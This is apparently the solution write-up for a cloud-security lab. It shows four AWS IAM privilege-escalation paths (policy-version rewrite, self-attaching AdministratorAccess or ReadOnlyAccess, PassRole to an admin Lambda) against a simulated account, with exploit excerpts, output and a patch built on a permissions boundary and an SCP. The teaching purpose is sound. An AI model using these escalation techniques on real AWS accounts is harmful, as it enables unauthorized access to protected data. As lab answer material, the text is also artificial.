# Solution — Lab 13a IAM policy evaluator & privilege escalation

> **Spoiler warning.** This contains all four escalation paths and the full patch. Try the hints in [LAB.md](LAB.md) first.
>
> **Time to follow along:** 45–75 minutes. **Where to run it:** any shell with Python 3.10+ (Linux or macOS). No AWS account is needed: the "account" is a JSON file and `engine/iam_eval.py` simulates AWS. All commands run from the lab directory:
> `cd modules/13-cloud-security/labs/iam-privesc-evaluator`

---

## 1. The bug in one paragraph

`vulnerable/account.json` gives the developer `dev-alice` a "self-service" policy, `DevPolicy`, whose statements each look reasonable but together let her write her own permissions. `IterateOnOwnPolicy` allows `iam:CreatePolicyVersion` on `policy/Dev*` — which includes `DevPolicy` itself, the policy attached to her, and `--set-as-default` needs no extra permission. `SelfServiceAttach` allows `iam:AttachUserPolicy` on `user/${aws:username}` but puts no condition on *which* policy (`iam:PolicyARN`), so she can attach `AdministratorAccess` (or `ReadOnlyAccess`, which includes `s3:GetObject` on `*`). `PassRolesToLambda` allows `iam:PassRole` on `*`, and `LambdaDev` allows `lambda:*` on `*`, so she can create a Lambda that runs as `ops-admin-role` (AdministratorAccess) and invoke it. There is no permissions boundary and the SCP is `FullAWSAccess`, so nothing caps any of this. Four independent routes to `s3://prod-secrets/flag.txt`.

## 2. Background you need

**The evaluation order** (implemented in `evaluate()` in `engine/iam_eval.py`, and the part to know cold):

```
 1. Explicit Deny in ANY policy (SCP, RCP, resource, identity, boundary, session)?  → DENY
 2. RCPs (s3/sts/kms/sqs/secretsmanager): every level allows?            no → DENY
 3. SCPs: does EVERY level (root, OU, account) have an Allow?            no → DENY
 4. Same-account resource policy naming this exact principal?           yes → ALLOW
 5. Identity-based policy Allow?                                          no → DENY
 6. Permissions boundary present and does NOT allow?                    yes → DENY
 7. Session policy present and does NOT allow?                          yes → DENY
                                                                              → ALLOW
```

Consequences:
- SCPs, boundaries and session policies **never grant** anything. They only cap. Effective permissions = identity ∩ boundary ∩ SCP (∩ session).
- An explicit Deny wins over every Allow, anywhere.
- **Escalation primitives** are actions that (a) change a policy that applies to you, or (b) let a more privileged principal run your code (`iam:PassRole` + a compute service).
- `iam:PassRole` is checked when you hand a role to a service. The `iam:PassedToService` condition key says which service.

Module README: [§3.4 The policy evaluation logic](../../README.md#34-the-policy-evaluation-logic-the-part-to-know-cold), [§3.5 Permissions boundary](../../README.md#permissions-boundary-delegating-iam-safely), [§4 IAM privilege escalation](../../README.md#4-iam-privilege-escalation).

## 3. Step-by-step walkthrough

### Step 1 — Confirm the evaluator's semantics

```bash
python3 engine/selftest.py
```

```
ok  default is implicit deny                                       -> implicit deny (no identity-based allow)
ok  identity allow                                                 -> allowed
ok  explicit deny beats allow                                      -> explicit deny (identity policy #1)
ok  action match is case-insensitive                               -> allowed
ok  NotAction+Allow grants unrelated services (pitfall)            -> allowed
ok  NotAction+Allow still excludes listed                          -> implicit deny (no identity-based allow)
ok  boundary caps identity allow                                   -> implicit deny (permissions boundary)
ok  boundary alone grants nothing                                  -> implicit deny (no identity-based allow)
ok  SCP must allow at every level                                  -> implicit deny (SCP level 1)
ok  SCP allow everywhere                                           -> allowed
ok  SCP alone grants nothing                                       -> implicit deny (no identity-based allow)
...
ok  same-account resource policy naming user is enough             -> allowed by resource-based policy
ok  same-account resource policy naming account root delegates to IAM -> implicit deny (no identity-based allow)
...
26/26 semantics checks passed
```

This answers LAB.md step 1:

- **Can an SCP grant?** No — `SCP alone grants nothing` ends at step 5 with "no identity-based allow".
- **Why does `Allow` + `NotAction: iam:*` grant `ec2:TerminateInstances`?** `NotAction` means "every action *except* these". An Allow with `NotAction: iam:*` allows all of EC2, S3, KMS, ... It does not mean "deny IAM".
- **When is a same-account resource-policy Allow enough on its own?** When it names the exact principal ARN (user or session ARN), step 4. If it names the account root (`arn:aws:iam::111122223333:root`), it delegates to IAM and an identity Allow is still needed.

### Step 2 — Enumerate as alice

Read `vulnerable/account.json` like the output of `aws iam get-account-authorization-details`. Alice has one policy, `DevPolicy`:

```bash
python3 -c "import json;d=json.load(open('vulnerable/account.json'));print(json.dumps(d['managed_policies']['arn:aws:iam::111122223333:policy/DevPolicy']['versions']['v1']['Statement'],indent=1))"
```

```
[
 {
  "Sid": "S3Dev",
  "Effect": "Allow",
  "Action": "s3:*",
  "Resource": [
   "arn:aws:s3:::dev-bucket",
   "arn:aws:s3:::dev-bucket/*"
  ]
 },
 {
  "Sid": "LambdaDev",
  "Effect": "Allow",
  "Action": "lambda:*",
  "Resource": "*"
 },
 {
  "Sid": "PassRolesToLambda",
  "Effect": "Allow",
  "Action": "iam:PassRole",
  "Resource": "*"
 },
 {
  "Sid": "IterateOnOwnPolicy",
  "Effect": "Allow",
  "Action": [
   "iam:CreatePolicyVersion",
   "iam:GetPolicy",
   "iam:GetPolicyVersion",
   "iam:ListPolicyVersions"
  ],
  "Resource": "arn:aws:iam::111122223333:policy/Dev*"
 },
 {
  "Sid": "SelfServiceAttach",
  "Effect": "Allow",
  "Action": "iam:AttachUserPolicy",
  "Resource": "arn:aws:iam::111122223333:user/${aws:username}"
 }
]
```

The escalation-relevant actions, and what else in the account makes them dangerous:

| Alice's action | Combined with | Leads to |
|---|---|---|
| `iam:CreatePolicyVersion` on `policy/Dev*` | `DevPolicy` is attached to alice | rewrite her own policy |
| `iam:AttachUserPolicy` on herself | `AdministratorAccess` and `ReadOnlyAccess` exist as managed policies | attach any policy to herself |
| `iam:PassRole` on `*` + `lambda:*` on `*` | `ops-admin-role` trusts `lambda.amazonaws.com` and has AdministratorAccess | run code as admin |

`ops-admin-role` is the "more privileged principal" here: alice can't assume it (its trust policy only trusts Lambda), but she can make Lambda assume it for her.

### Step 3 — Run the exploit against the vulnerable account

```bash
python3 exploit/escalate.py vulnerable/account.json; echo "rc=$?"
```

```
[*] baseline: arn:aws:iam::111122223333:user/dev-alice is not authorized to perform s3:GetObject on arn:aws:s3:::prod-secrets/flag.txt: implicit deny (no identity-based allow)
[+] CreatePolicyVersion --set-as-default     -> GOT FLAG: FLAG{iam-privesc-prod-db-password=hunter2}
[+] AttachUserPolicy AdministratorAccess     -> GOT FLAG: FLAG{iam-privesc-prod-db-password=hunter2}
[+] AttachUserPolicy ReadOnlyAccess          -> GOT FLAG: FLAG{iam-privesc-prod-db-password=hunter2}
[-] DeleteUserPermissionsBoundary            -> blocked: arn:aws:iam::111122223333:user/dev-alice is not authorized to perform iam:DeleteUserPermissionsBoundary on arn:aws:iam::111122223333:user/dev-alice: implicit deny (no identity-based allow)
[+] PassRole -> Lambda -> Invoke             -> GOT FLAG: FLAG{iam-privesc-prod-db-password=hunter2}
EXPLOIT SUCCEEDED (4 path(s): CreatePolicyVersion --set-as-default, AttachUserPolicy AdministratorAccess, AttachUserPolicy ReadOnlyAccess, PassRole -> Lambda -> Invoke)
rc=0
```

**What it means.**

- The **baseline** line proves alice can't read the flag directly: she has no Allow for `prod-secrets`.
- Four paths succeed. Each one ran against a **fresh copy** of the account, so they are independent (path 2 didn't benefit from path 1's rewrite).
- `DeleteUserPermissionsBoundary` is blocked here — alice has no permission for it, and there's no boundary to delete anyway. It's in the exploit because it becomes the obvious next move once a boundary exists (and the patch has to block it).

**Under the hood, path by path:**

```
 Path 1  CreatePolicyVersion(DevPolicy, {"Action":"*","Resource":"*"}, set_as_default=True)
         authorize("iam:CreatePolicyVersion", policy/DevPolicy)  ✔ IterateOnOwnPolicy (policy/Dev*)
         DevPolicy default → v2 = Allow * on *     ── alice is now admin

 Path 2  AttachUserPolicy(user/dev-alice, AdministratorAccess)
         authorize("iam:AttachUserPolicy", user/dev-alice, {iam:PolicyARN: ...AdministratorAccess})
         ✔ SelfServiceAttach: resource user/${aws:username} → user/dev-alice; no condition on PolicyARN

 Path 3  same with ReadOnlyAccess  → "s3:Get*" on "*" includes prod-secrets/flag.txt

 Path 4  lambda_create_function("dev-backdoor-ops-admin-role", role=ops-admin-role)
           authorize lambda:CreateFunction  ✔ LambdaDev (*)
           authorize iam:PassRole on role/ops-admin-role {iam:PassedToService: lambda}  ✔ (*)
           trust policy of ops-admin-role allows lambda.amazonaws.com  ✔
         lambda_invoke → code runs as assumed-role/ops-admin-role/...  → s3:GetObject ✔ (Admin)
```

Note the simulator's comment in `iam_create_policy_version`: *"Real AWS: --set-as-default needs ONLY iam:CreatePolicyVersion."* Many people assume `iam:SetDefaultPolicyVersion` is also required. It isn't.

### Step 4 — Watch the evaluator decide (trace)

Save this small tracer in a temp dir. It wraps `evaluate()` and prints the trace for every API call alice makes on path 3:

```bash
T=$(mktemp -d)
cat > "$T/trace.py" <<'EOF'
import sys; sys.path.insert(0, "engine")
import iam_eval
from iam_eval import Account, AccessDenied
_orig = iam_eval.evaluate
def traced(req):
    d = _orig(req)
    print(f"  {req.action} on {req.resource}\n    -> {d.reason}\n    trace: {d.trace}")
    return d
iam_eval.evaluate = traced
for f in sys.argv[1:]:
    print("==", f)
    a = Account.load(f)
    alice = a.principal_user("dev-alice")
    try:
        a.iam_attach_user_policy(alice, "dev-alice", "arn:aws:iam::aws:policy/ReadOnlyAccess")
        a.s3_get_object(a.principal_user("dev-alice"), "prod-secrets", "flag.txt")
    except AccessDenied:
        pass
EOF
python3 "$T/trace.py" vulnerable/account.json patched/account.json
```

```
== vulnerable/account.json
  iam:AttachUserPolicy on arn:aws:iam::111122223333:user/dev-alice
    -> allowed
    trace: ['no explicit deny', 'SCPs allow at every level', 'identity-based Allow']
  s3:GetObject on arn:aws:s3:::prod-secrets/flag.txt
    -> allowed
    trace: ['no explicit deny', 'SCPs allow at every level', 'identity-based Allow']
== patched/account.json
  iam:AttachUserPolicy on arn:aws:iam::111122223333:user/dev-alice
    -> allowed
    trace: ['no explicit deny', 'SCPs allow at every level', 'identity-based Allow', 'permissions boundary allows']
  s3:GetObject on arn:aws:s3:::prod-secrets/flag.txt
    -> implicit deny (permissions boundary)
    trace: ['no explicit deny', 'SCPs allow at every level', 'identity-based Allow', 'permissions boundary does not allow']
```

This is the key lesson of the patch in one picture. In the patched account the business requirement still works — alice **can** self-attach ReadOnlyAccess, and her identity policies now **do** allow `s3:GetObject` on the flag — but step 6 stops it: the boundary only allows S3 on `dev-*`.

```
           identity policies          boundary (DevBoundary)       SCP
         ┌──────────────────────┐   ┌───────────────────────┐   ┌────────┐
         │ DevPolicy            │   │ s3:* on dev-*         │   │ * on * │
         │ + ReadOnlyAccess     │ ∩ │ lambda:* on dev-*     │ ∩ │ minus  │  = effective
         │   (s3:Get* on *)     │   │ PassRole dev-lambda-* │   │ policy │
         └──────────────────────┘   │ iam Get/List/Attach   │   │ rewrite│
                                    └───────────────────────┘   └────────┘
     prod-secrets/flag.txt:  ✔ identity      ✘ boundary                      → DENY
```

### Step 5 — Run the exploit against the patched account

```bash
python3 exploit/escalate.py patched/account.json; echo "rc=$?"
```

```
[*] baseline: arn:aws:iam::111122223333:user/dev-alice is not authorized to perform s3:GetObject on arn:aws:s3:::prod-secrets/flag.txt: implicit deny (no identity-based allow)
[-] CreatePolicyVersion --set-as-default     -> blocked: arn:aws:iam::111122223333:user/dev-alice is not authorized to perform iam:CreatePolicyVersion on arn:aws:iam::111122223333:policy/DevPolicy: explicit deny (SCP[level 1])
[-] AttachUserPolicy AdministratorAccess     -> blocked: arn:aws:iam::111122223333:user/dev-alice is not authorized to perform iam:AttachUserPolicy on arn:aws:iam::111122223333:user/dev-alice: implicit deny (no identity-based allow)
[-] AttachUserPolicy ReadOnlyAccess          -> blocked: arn:aws:iam::111122223333:user/dev-alice is not authorized to perform s3:GetObject on arn:aws:s3:::prod-secrets/flag.txt: implicit deny (permissions boundary)
[-] DeleteUserPermissionsBoundary            -> blocked: arn:aws:iam::111122223333:user/dev-alice is not authorized to perform iam:DeleteUserPermissionsBoundary on arn:aws:iam::111122223333:user/dev-alice: explicit deny (SCP[level 1])
[-] PassRole -> Lambda -> Invoke             -> blocked: arn:aws:sts::111122223333:assumed-role/dev-lambda-exec/dev-backdoor-dev-lambda-exec is not authorized to perform s3:GetObject on arn:aws:s3:::prod-secrets/flag.txt: implicit deny (no identity-based allow)
EXPLOIT FAILED
rc=1
```

Read each "blocked" reason carefully — they are stopped by **different** layers:

| Path | Blocked at | By |
|---|---|---|
| CreatePolicyVersion | step 1 | SCP explicit Deny `OnlyPlatformAdminsRewritePolicies` (the boundary's `NeverRewriteIam` would also deny it, and `DevPolicy` no longer grants it) |
| Attach AdministratorAccess | step 5 | `ArnEquals iam:PolicyARN = ReadOnlyAccess` condition doesn't match → no identity Allow |
| Attach ReadOnlyAccess | the attach **succeeds**; the read fails at step 6 | boundary doesn't allow `prod-secrets` |
| DeleteUserPermissionsBoundary | step 1 | SCP explicit Deny |
| PassRole → Lambda | the last role tried, `dev-lambda-exec`, works but has no access to `prod-secrets` | `ops-admin-role` was refused earlier at `iam:PassRole` (resource must be `role/dev-lambda-*`), so only the harmless dev role can be passed |

The PassRole line shows only the *last* error from the loop. The exploit tries every role: for `ops-admin-role`, `lambda:CreateFunction` on `function:dev-backdoor-ops-admin-role` is allowed (it matches `dev-*`), but `iam:PassRole` on `role/ops-admin-role` is not.

## 4. The exploit, explained line by line

```python
STAR = {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}
def loot(acct, principal):
    return acct.s3_get_object(principal, "prod-secrets", "flag.txt")
```
The goal and the "admin" policy document used in path 1.

```python
def path_create_policy_version(acct):
    me = acct.principal_user(ME)
    acct.iam_create_policy_version(me, DEVPOLICY, STAR, set_as_default=True)
    return loot(acct, acct.principal_user(ME))
```
`aws iam create-policy-version --set-as-default`. Note `principal_user(ME)` is called **again** before looting, so the evaluator re-reads her now-rewritten policies (like a fresh API call in AWS, where policy changes apply within seconds).

```python
def path_attach_admin(acct):
    acct.iam_attach_user_policy(me, ME, ADMIN)
```
Inside the simulator this calls `authorize(p, "iam:AttachUserPolicy", user_arn(user), {"iam:PolicyARN": policy_arn})`. The policy ARN is passed as a **condition key**, not a resource — the resource is the user. That's why `SelfServiceAttach` (resource = herself) doesn't stop it.

```python
def _payload(acct, role_session, event):
    return acct.s3_get_object(role_session, "prod-secrets", "flag.txt")

def path_passrole_lambda(acct):
    for role in acct.d["roles"]:
        fn = f"dev-backdoor-{role}"
        try:
            acct.lambda_create_function(me, fn, role, _payload)
            return acct.lambda_invoke(me, fn)
        except AccessDenied as e:
            last = e
```
The attacker's Lambda code is `_payload`. `lambda_invoke` builds `principal_role_session(fn["role"], name)` and runs the code **as that role** — alice never holds the admin credentials herself, she just borrows the role through a service. Naming the function `dev-backdoor-*` is deliberate: it matches a `function:dev-*` scope, so the patch can't rely on the function name alone.

```python
for name, fn in PATHS:
    acct = Account.load(acct_file)    # fresh copy per path
```
Independence: a path counts only if it works on its own.

## 5. The fix, explained

### DevPolicy (identity policy)

```diff
-{ "Sid": "LambdaDev", "Effect": "Allow", "Action": "lambda:*", "Resource": "*" },
-{ "Sid": "PassRolesToLambda", "Effect": "Allow", "Action": "iam:PassRole", "Resource": "*" },
-{ "Sid": "IterateOnOwnPolicy", "Effect": "Allow",
-  "Action": [ "iam:CreatePolicyVersion", "iam:GetPolicy", "iam:GetPolicyVersion", "iam:ListPolicyVersions" ],
-  "Resource": "arn:aws:iam::111122223333:policy/Dev*" },
-{ "Sid": "SelfServiceAttach", "Effect": "Allow", "Action": "iam:AttachUserPolicy",
-  "Resource": "arn:aws:iam::111122223333:user/${aws:username}" }
+{ "Sid": "LambdaDev", "Effect": "Allow", "Action": "lambda:*",
+  "Resource": "arn:aws:lambda:*:111122223333:function:dev-*" },
+{ "Sid": "PassOnlyDevLambdaRoles", "Effect": "Allow", "Action": "iam:PassRole",
+  "Resource": "arn:aws:iam::111122223333:role/dev-lambda-*",
+  "Condition": { "StringEquals": { "iam:PassedToService": "lambda.amazonaws.com" } } },
+{ "Sid": "ReadOwnPolicy", "Effect": "Allow",
+  "Action": [ "iam:GetPolicy", "iam:GetPolicyVersion", "iam:ListPolicyVersions" ],
+  "Resource": "arn:aws:iam::111122223333:policy/Dev*" },
+{ "Sid": "SelfServiceAttachReadOnlyOnly", "Effect": "Allow", "Action": "iam:AttachUserPolicy",
+  "Resource": "arn:aws:iam::111122223333:user/${aws:username}",
+  "Condition": { "ArnEquals": { "iam:PolicyARN": "arn:aws:iam::aws:policy/ReadOnlyAccess" } } }
```

### New: permissions boundary `DevBoundary` on alice

```json
{ "Sid": "CeilingS3",       "Effect": "Allow", "Action": "s3:*",     "Resource": ["arn:aws:s3:::dev-*", "arn:aws:s3:::dev-*/*"] },
{ "Sid": "CeilingLambda",   "Effect": "Allow", "Action": "lambda:*", "Resource": "arn:aws:lambda:*:111122223333:function:dev-*" },
{ "Sid": "CeilingPassRole", "Effect": "Allow", "Action": "iam:PassRole", "Resource": "arn:aws:iam::111122223333:role/dev-lambda-*" },
{ "Sid": "CeilingIamRead",  "Effect": "Allow", "Action": ["iam:Get*", "iam:List*", "iam:AttachUserPolicy"], "Resource": "*" },
{ "Sid": "NeverRewriteIam", "Effect": "Deny",
  "Action": ["iam:CreatePolicyVersion", "iam:SetDefaultPolicyVersion", "iam:PutUserPolicy",
             "iam:PutUserPermissionsBoundary", "iam:DeleteUserPermissionsBoundary",
             "iam:CreateAccessKey", "iam:CreateLoginProfile", "iam:UpdateAssumeRolePolicy"], "Resource": "*" }
```

### New: SCP at the OU level

```json
{ "Sid": "OnlyPlatformAdminsRewritePolicies", "Effect": "Deny",
  "Action": ["iam:CreatePolicyVersion", "iam:SetDefaultPolicyVersion",
             "iam:DeleteUserPermissionsBoundary", "iam:DeleteRolePermissionsBoundary"],
  "Resource": "*",
  "Condition": { "ArnNotLike": { "aws:PrincipalArn": "arn:aws:iam::*:role/platform-admin" } } }
```

| Change | Closes | Why |
|---|---|---|
| No `CreatePolicyVersion` in DevPolicy | path 1 | She can no longer rewrite any policy. |
| `ArnEquals iam:PolicyARN` | path 2 | The attach is allowed only for one specific policy. |
| Boundary ceiling on S3 | path 3 | Attaching ReadOnly still "works", but the boundary intersects it down to `dev-*`. |
| PassRole scoped to `role/dev-lambda-*` + `iam:PassedToService` | path 4 | She can only hand low-privilege dev roles, and only to Lambda. |
| `lambda:*` scoped to `function:dev-*` | defence in depth | She can't modify or invoke other teams' (possibly privileged) functions. |
| Boundary `NeverRewriteIam` explicit Deny | future paths | Even if someone later grants her `PutUserPolicy`/`CreateAccessKey`, the Deny wins (step 1). It also stops her deleting the boundary. |
| SCP Deny | everyone in the OU | Holds even if AdministratorAccess is attached by mistake; SCPs can't be changed from inside the member account. |

The core idea: whatever alice adds to her **identity** policies, her effective permissions stay ≤ boundary ∩ SCP. To grow them she must change the boundary or the SCP, and both are explicitly protected.

**What it does NOT cover:**

- Other principals with broad IAM rights (a CI role, `admin-bob`'s keys) are untouched.
- Boundaries only work if they're **required**. Without a condition `iam:PermissionsBoundary` on `iam:CreateUser`/`iam:CreateRole`, a principal that can create roles can create one *without* a boundary and pass it (stretch goal 4).
- `ReadOnlyAccess` is still broad in real AWS (SSM parameters, Lambda env vars, `secretsmanager:Describe*`); the boundary is what contains it.
- A same-account resource policy naming alice's exact ARN is allowed at step 4, **before** the boundary is checked — a bucket policy that names her bypasses the boundary.
- Paths outside this simulator: `ec2:RunInstances` + instance profile, `glue:CreateDevEndpoint`, `cloudformation:CreateStack`, `iam:UpdateAssumeRolePolicy`, etc.

## 6. Verify

```bash
bash test.sh; echo "rc=$?"
```

```
== evaluator semantics self-test
26/26 semantics checks passed
== exploit vs vulnerable
[*] baseline: arn:aws:iam::111122223333:user/dev-alice is not authorized to perform s3:GetObject on arn:aws:s3:::prod-secrets/flag.txt: implicit deny (no identity-based allow)
[+] CreatePolicyVersion --set-as-default     -> GOT FLAG: FLAG{iam-privesc-prod-db-password=hunter2}
[+] AttachUserPolicy AdministratorAccess     -> GOT FLAG: FLAG{iam-privesc-prod-db-password=hunter2}
[+] AttachUserPolicy ReadOnlyAccess          -> GOT FLAG: FLAG{iam-privesc-prod-db-password=hunter2}
[-] DeleteUserPermissionsBoundary            -> blocked: ...
[+] PassRole -> Lambda -> Invoke             -> GOT FLAG: FLAG{iam-privesc-prod-db-password=hunter2}
EXPLOIT SUCCEEDED (4 path(s): CreatePolicyVersion --set-as-default, AttachUserPolicy AdministratorAccess, AttachUserPolicy ReadOnlyAccess, PassRole -> Lambda -> Invoke)
ok: exploit succeeded vs vulnerable
== exploit vs patched
[*] baseline: ...
[-] CreatePolicyVersion --set-as-default     -> blocked: ... explicit deny (SCP[level 1])
[-] AttachUserPolicy AdministratorAccess     -> blocked: ... implicit deny (no identity-based allow)
[-] AttachUserPolicy ReadOnlyAccess          -> blocked: ... implicit deny (permissions boundary)
[-] DeleteUserPermissionsBoundary            -> blocked: ... explicit deny (SCP[level 1])
[-] PassRole -> Lambda -> Invoke             -> blocked: ... implicit deny (no identity-based allow)
EXPLOIT FAILED
ok: exploit failed vs patched
PASS
rc=0
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Your patched account still leaks via ReadOnlyAccess | You restricted *which* policy can be attached but ReadOnly is the allowed one and includes `s3:Get*` on `*` | Add a permissions boundary that caps S3 to `dev-*` |
| The business requirement breaks: attaching ReadOnly is denied | Boundary doesn't include `iam:AttachUserPolicy` | Boundary must *also* allow the action (it's an intersection) — see `CeilingIamRead` |
| PassRole path still works | You scoped `iam:PassRole` but left `ops-admin-role` matching (e.g. `role/*-role`) | Use a naming convention that only dev roles match (`role/dev-lambda-*`) |
| Path 1 still works after removing `SetDefaultPolicyVersion` | `--set-as-default` needs only `CreatePolicyVersion` | Remove/deny `iam:CreatePolicyVersion` |
| `ArnEquals` condition never matches | Key name typo (`iam:PolicyArn` vs `iam:PolicyARN`) or a mistyped ARN | Copy the exact key and ARN; the simulator passes `iam:PolicyARN` |
| SCP Deny also blocks your admin | No exception for the platform role | Add `ArnNotLike aws:PrincipalArn ...platform-admin` |
| `KeyError` in the simulator | A policy ARN referenced in `attached_policies`/`permissions_boundary` isn't defined in `managed_policies` | Define every managed policy you reference |

## 8. Check your understanding

<details><summary>1. Alice's identity policies allow <code>s3:GetObject</code> on <code>*</code>. Her boundary allows <code>s3:*</code> on <code>dev-*</code>. The SCP allows <code>*</code>. Can she read <code>prod-secrets/flag.txt</code>? Can she read <code>dev-bucket/readme.txt</code>?</summary>

No for prod-secrets (boundary doesn't allow — step 6). Yes for dev-bucket (identity ∩ boundary ∩ SCP all allow). Effective permissions are the intersection.
</details>

<details><summary>2. Why didn't <code>"Resource": "user/${aws:username}"</code> make self-attach safe?</summary>

It restricts *who* receives the policy (only herself), not *which* policy is attached. The attached policy's ARN is the `iam:PolicyARN` condition key, which the vulnerable statement doesn't constrain. Attaching AdministratorAccess to yourself is the escalation.
</details>

<details><summary>3. Alice can't assume <code>ops-admin-role</code> (its trust policy trusts only Lambda). How does path 4 still give her its permissions?</summary>

`iam:PassRole` lets her hand the role to Lambda, and Lambda (which the trust policy does trust) assumes it to run her code. She borrows the role through a service. That's why PassRole must be scoped by resource and `iam:PassedToService`.
</details>

<details><summary>4. Why put the anti-rewrite Deny in both the boundary and an SCP?</summary>

The boundary only applies to principals that have it; the SCP applies to every principal in the OU (except the carved-out platform-admin role), including ones someone forgets to give a boundary to or accidentally grants AdministratorAccess. And the SCP can't be modified from within the member account, so an admin in that account can't remove it.
</details>

<details><summary>5. What is the next escalation an attacker would try against the patched design, and what blocks it?</summary>

Create a new role or user without a boundary and pass/use it. It's blocked only if `iam:CreateRole`/`iam:CreateUser` are denied, or allowed only with a condition requiring `iam:PermissionsBoundary` = DevBoundary. (In this lab alice has no create permissions at all.)
</details>
